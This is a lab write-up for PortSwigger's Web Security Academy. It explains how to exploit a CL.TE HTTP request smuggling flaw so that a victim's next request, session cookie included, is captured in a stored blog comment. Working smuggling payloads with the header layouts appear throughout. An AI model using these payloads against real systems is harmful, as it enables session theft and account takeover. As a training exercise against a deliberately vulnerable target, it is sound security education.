---
title: "Capture Requests from Other Users | PortSwigger"
description: >-
  Capture Requests from Other Users notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Capture Requests from Other Users

### Exploiting HTTP Request Smuggling to Capture Other Users' Requests

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests" %}

The lab is setting up a front-end server and a back-end server. The front-end **does not support the chunked encoding**. /
The objective is to **smuggler** a request to the back-end so that **the next user request** is **stored by the application**. /
Then, **recover this request** and use the **cookies of the victim** to access his account.

The lab simulates a victim user: all the few POST requests sent, the victim executes his own request. /
Sometimes it is necessary to repeat the attack several times.

> Although the lab allows the HTTP/2, the solution must use **HTTP/1** as some techniques are only possible in this protocol.
"
" The front-end interprets **Content-Length**, while the back-end treats **Transfer-Encoding: chunked**, creating an exploitable offset.
"
" The Burp extension  HTTP Request Smuggler  can help manually correct lengths.

#### 1. **Request Interpreted by Front-end**

The front-end reads `Content-Length: 13`, then also sees `Transfer-Encoding: chunked`:

```http
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

postId=6
```

After the end of the chunk (`0`), an additional backend request is added.

<figure><img src="../../.gitbook/assets/{93FFD63E-6930-4F60-9DF0-AD8C5E0A855C}.png" alt=""><figcaption></figcaption></figure>

#### 2. **Injection of a POST Request to Publish a Comment**

You build a smuggled query containing a second complete query:

```http
POST / HTTP/1.1
Host: 0a36007e032121be824c43d100150069.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 285
Transfer-Encoding: chunked

0

postId=6
POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=jjCIZY2wVTQVhJ6tfWqnEV3pftTw4Rus
Content-Length: 130
csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=6&comment=test&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```

Result:/
The smuggled query is treated as if it came from your own session, and the application publishes the comment.

<figure><img src="../../.gitbook/assets/{8843211B-4439-42E0-9144-2F44B8B84C1B}.png" alt=""><figcaption></figcaption></figure>

#### 3. **Forcing the Victim to Publish a Comment**

You modify the body to:

{% code overflow="wrap" %}
```http
csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=6&comment=HackedByJordan&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```
{% endcode %}

```http
POST / HTTP/1.1
Host: 0a36007e032121be824c43d100150069.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 287
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=jjCIZY2wVTQVhJ6tfWqnEV3pftTw4Rus
Content-Length: 134

csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=7&comment=HackedByJordan&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```

and send a similar request. /
When reloading, the app displays **Thanks for your comment**, indicating that the victim posted this comment.

<figure><img src="../../.gitbook/assets/{E8F8B551-3EDC-4093-A704-DE678BE2280B}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{99F1158C-338E-4999-9A79-62594A94CF36}.png" alt=""><figcaption></figcaption></figure>

#### 4. **Prepare the Capture of the Victim's Motion**

To capture the entire request of the victim user, you greatly increase the `Content-Length` so that the back-end consumes the following query as content:

```http
Content-Length: 1000

csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=4&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com&comment=HACKED
```

The next request sent by the victim is then absorbed into the body expected... /
and becomes **consultable in the storage of the application**.

<figure><img src="../../.gitbook/assets/{6876BA0B-A425-4EF5-9C57-A42417B48CEF}.png" alt=""><figcaption></figcaption></figure>
